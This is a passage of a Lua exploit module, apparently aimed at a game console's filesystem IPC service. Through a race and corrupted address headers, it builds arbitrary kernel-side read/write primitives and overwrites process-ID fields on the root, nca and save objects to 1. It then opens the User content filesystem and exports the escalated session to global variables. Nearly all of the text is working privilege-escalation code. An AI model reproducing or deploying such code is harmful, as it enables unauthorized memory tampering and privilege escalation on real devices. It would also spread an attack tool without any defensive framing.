                for k = 1, #all_targets do pts[k] = all_targets[k] end
                pts[#pts + 1] = math_floor(page / config.CONTROL_SIZE) * config.CONTROL_SIZE
                local ok_mp, mplan = pcall(FS.build_lower_window_plan, page, storage_size, address_cycle, pts)
                if ok_mp and mplan and fs.check_address_header_encoding(mplan.bytes, setup.handles.savedHandle).ok then
                    log(str_format("PROMOTE: candidate %d anchor %d planOffset=0x%x",
                        ai, mi, mplan.readOffset))
                    alias_res.activeReadOffset = mplan.readOffset
                    local mhc = RACE.install_address_header(rt, fs, setup, config, campaign_state,
                        mplan.bytes, "cache-meta-" .. mi, log_fn, should_stop)
                    if not mhc.ok then break end
                    active_plan = mplan
                    local pwin = {start = page, ["end"] = page + anchor.window.length}
                    local pa = M.read_fs_address_bytes(rt, fs, config, mplan, candidate_handle, page, anchor.window.length, buf_a, pwin)
                    local pb = pa.ok and M.read_fs_address_bytes(rt, fs, config, mplan, candidate_handle, page, anchor.window.length, buf_b, pwin) or {ok = false}
                    log(str_format("PROMOTE: candidate %d anchor %d pageReads pa=%s pb=%s",
                        ai, mi, tostring(pa.ok), tostring(pb.ok)))
                    if pa.ok and pb.ok then
                        local aoff = anchor.window.anchorOffset
                        if P.u64(pa.str, aoff) == anchor.nodeAddress and
                           P.u64(pa.str, aoff + 8) == anchor.nodeAddress and
                           P.u64(pb.str, aoff) == anchor.nodeAddress then
                            local id_res = M.inspect_fsp_identity_targets(rt, fs, config, mplan, candidate_handle, capture_buf, log_fn, scan_should_stop)
                            log(str_format("PROMOTE: candidate %d anchor %d inspectOk=%s retryable=%s",
                                ai, mi, tostring(id_res.ok), tostring(id_res.rootCandidateRetryable)))
                            if id_res.aborted then return {ok = false, failureReason = "scan-aborted"} end
                            if id_res.ok then
                                local wc = candidate_plans[ai].candidate
                                local wh = (wc.changedHeader and wc.changedHeader > 0)
                                    and ((wc.changedHeader == 8) and "8" or str_format("0x%x", wc.changedHeader))
                                    or (wc.zeroTail and "zeroTail" or "zeroAfter32")
                                log(str_format("PROMOTE MATCH: target=0x%x hdr=%s strength=%d",
                                    wc.target, wh, wc.strength))
                                verified_root = id_res
                                setup.handles.domainSession = id_res.domainSession
                                break
                            end
                        else
                            log(str_format("PROMOTE: candidate %d anchor %d node mismatch", ai, mi))
                        end
                    else
                        log(str_format("PROMOTE: candidate %d anchor %d plan unavailable ok=%s",
                            ai, mi, tostring(ok_mp)))
                    end
                else
                    log(str_format("PROMOTE: candidate %d anchor %d plan invalid ok=%s",
                        ai, mi, tostring(ok_mp)))
                end
            end
        else
            log(str_format("PROMOTE: candidate %d window check failed", ai))
        end
        if verified_root then break end
    end

    if not verified_root then
        return {ok = false, failureReason = "root-identity-not-verified"}
    end

    -- Phase 2 & 3: Install Retained Two-Bucket Endpoint & Promote PIDs to 1
    local targets        = verified_root.verifiedIdentityTargets
    local domain_session = verified_root.domainSession
    local layout         = targets.retainedCache
    local array_addr     = layout.array
    local owner_addr     = layout.owner

    local array_plan = FS.build_lower_window_plan(array_addr, storage_size, address_cycle,
        {math_floor(array_addr / config.CONTROL_SIZE) * config.CONTROL_SIZE})
    if not fs.check_address_header_encoding(array_plan.bytes, setup.handles.savedHandle).ok then
        return {ok = false, failureReason = "retained-array-encoding-rejected"}
    end
    local before_arr = nil
    alias_res.activeReadOffset = array_plan.readOffset
    for _ = 1, 6 do
        local ahc = RACE.install_address_header(rt, fs, setup, config, campaign_state,
            array_plan.bytes, "cache-retained-array", log_fn, should_stop)
        if not ahc.ok then
            return {ok = false, failureReason = "retained-array-plan-install-failed"}
        end
        active_plan = array_plan
        local probe = M.read_fs_address_bytes(rt, fs, config, array_plan, candidate_handle, array_addr, 0x5A0, capture_buf)
        if probe.ok and str_sub(probe.str, 1, 16) == str_sub(array_plan.str, 1, 16) then
            before_arr = probe
            break
        end
    end
    if not before_arr then
        return {ok = false, failureReason = "retained-array-snapshot-failed"}
    end
    alias_res.retainedEndpointActive = true

    local write_buf = rt.alloc_page(0x1000)
    local function logical_read(off, len)
        rt.memset(capture_buf, 0xA5, len)
        local r = fs.ipc_storage_read(candidate_handle, off, len, capture_buf)
        assert(r.transport == 0 and r.error == 0, "logical_read failed")
        return rt.rd(capture_buf, len)
    end
    local function logical_write(off, data_str)
        rt.wr(write_buf, data_str)
        local r = fs.ipc_storage_write(candidate_handle, off, write_buf, #data_str)
        assert(r.transport == 0 and r.error == 0, "logical_write failed")
    end
    local function bootstrap_write(addr, data_str)
        local off = addr - active_plan.addressBias
        logical_write(off, data_str)
        local rb = M.read_fs_address_bytes(rt, fs, config, active_plan, candidate_handle, addr, #data_str, buf_a)
        assert(rb.ok and rb.str == data_str, "bootstrap_write readback differs")
    end
    if str_sub(before_arr.str, 0x31, 0x5A0) ~= str_rep("\0", 0x5A0 - 0x30) then
        bootstrap_write(array_addr + 0x30, str_rep("\0", 0x5A0 - 0x30))
    end

    local data_offset       = 0x4000
    local data_entry_offset = 0x90
    local scratch_offset    = 0x5A0 - 0x18
    -- Install data descriptor at array + 0x90 pointing to array itself
    bootstrap_write(array_addr + data_entry_offset, make_cache_entry_str(data_offset, array_addr))
    -- Write canonical control descriptor at array + 0x00 via data channel
    logical_write(data_offset, make_cache_entry_str(0, array_addr))
    local ctrl_arr = logical_read(0, 0x5A0)
    assert(P.u64(ctrl_arr, 0) == 0 and P.u64(ctrl_arr, 8) == 0x4000, "retained control descriptor invalid")

    local ep = {
        array           = array_addr,
        owner           = owner_addr,
        arrayLength     = 0x5A0,
        dataOffset      = data_offset,
        dataEntryOffset = data_entry_offset,
        scratchOffset   = scratch_offset,
        pointer         = array_addr,
        canonical       = true,
        ready           = true
    }

    local function set_retained_pointer(target_addr)
        local entry_s = logical_read(ep.dataEntryOffset, 0x30)
        assert(P.u64(entry_s, 0) == ep.dataOffset and P.u64(entry_s, 8) == 0x4000 and
               str_byte(entry_s, 0x11) == 1 and P.u64(entry_s, 0x20) == ep.pointer,
               "retained data descriptor changed")
        if target_addr ~= ep.pointer then
            local p8 = P.u64s(target_addr)
            logical_write(ep.dataEntryOffset + 0x20, p8)
            assert(logical_read(ep.dataEntryOffset + 0x20, 8) == p8, "retained pointer readback differs")
            ep.pointer = target_addr
        end
    end

    local function retained_read(addr, len)
        local out = {}
        local at = 0
        while at < len do
            local take = math_min(0x4000, len - at)
            set_retained_pointer(addr + at)
            out[#out + 1] = logical_read(ep.dataOffset, take)
            at = at + take
        end
        return tbl_concat(out)
    end

    local function retained_write(addr, data_str)
        local at = 0
        while at < #data_str do
            local part = str_sub(data_str, at + 1, math_min(at + 0x4000, #data_str))
            set_retained_pointer(addr + at)
            logical_write(ep.dataOffset, part)
            assert(logical_read(ep.dataOffset, #part) == part, "retained write readback differs")
            at = at + #part
        end
    end

    set_retained_pointer(owner_addr)
    local owner_before = logical_read(data_offset, 0x78)
    assert(P.u32(owner_before, 0x58) == 10, "retained owner count before disable ~= 10")
    logical_write(data_offset + 0x58, P.u32s(0))
    local owner_after = logical_read(data_offset, 0x78)
    assert(P.u32(owner_after, 0x58) == 0, "retained owner count after disable ~= 0")

    for _, field in ipairs(targets.fields) do
        local cur = retained_read(field.object, field.objectSize)
        assert(cur == field.beforeStr, field.name .. " changed before PID write")
        if field.before ~= 1 then
            retained_write(field.object + field.pidOffset, P.u64s(1))
        end
        local expected = P.put_u64(field.beforeStr, field.pidOffset, 1)
        local after = retained_read(field.object, field.objectSize)
        assert(after == expected, field.name .. " PID=1 verification failed")
    end
    set_retained_pointer(array_addr)
    log("PROMOTION: all 3 objects (root, nca, save) verified with PID=1")

    local cmd110_pkt = P.domain_packet(domain_session.rootObj, 110, P.u32s(1))
    local open_rep = fs.send_packet(domain_session.handle, cmd110_pkt, setup.pktBuf, {domain = true, data_size = 0})
    assert(open_rep.transport == 0 and open_rep.result == 0 and #open_rep.objects == 1,
        "OpenContentStorageFileSystem(User=1) failed")
    local user_fs_obj = open_rep.objects[1]
    local user_fs_h   = fs.clone_object(domain_session.handle, user_fs_obj)
    assert(user_fs_h ~= 0, "clone User content filesystem failed")
    local listing = fs.ipc_list_directory(user_fs_h, "/", 3)
    rt.close_handle(user_fs_h)
    assert(listing.error == 0, "User content root listing failed")
    log(str_format("FINAL ACCESS: User content root listed (%d entries); session kept intact", #listing.entries))

    -- Export promoted state to _G.fsKaihen and _G.fspSrv
    _G.fspSrv = domain_session
    _G.fsKaihen = {
        domainSession   = {handle = domain_session.handle, rootObj = domain_session.rootObj},
        candidateHandle = candidate_handle,
        storageSize     = storage_size,
        endpoint        = {
            array           = ep.array,
            owner           = ep.owner,
            arrayLength     = ep.arrayLength,
            dataOffset      = ep.dataOffset,
            dataEntryOffset = ep.dataEntryOffset,
            scratchOffset   = ep.scratchOffset
        },
        domainLayout    = targets.domainLayout,
        identityObjects = {
            {name = "root", object = targets.fields[1].object, objectSize = 0x40, pidOffset = 0x30, pid = targets.fields[1].before},
            {name = "nca",  object = targets.fields[2].object, objectSize = 0x60, pidOffset = 0x20, pid = targets.fields[2].before},
            {name = "save", object = targets.fields[3].object, objectSize = 0x60, pidOffset = 0x28, pid = targets.fields[3].before},
        }
    }

    return {
        ok                = true,
        promotionRetained = true,
        domainSession     = domain_session,
        retainedEndpoint  = ep
    }
end

return M
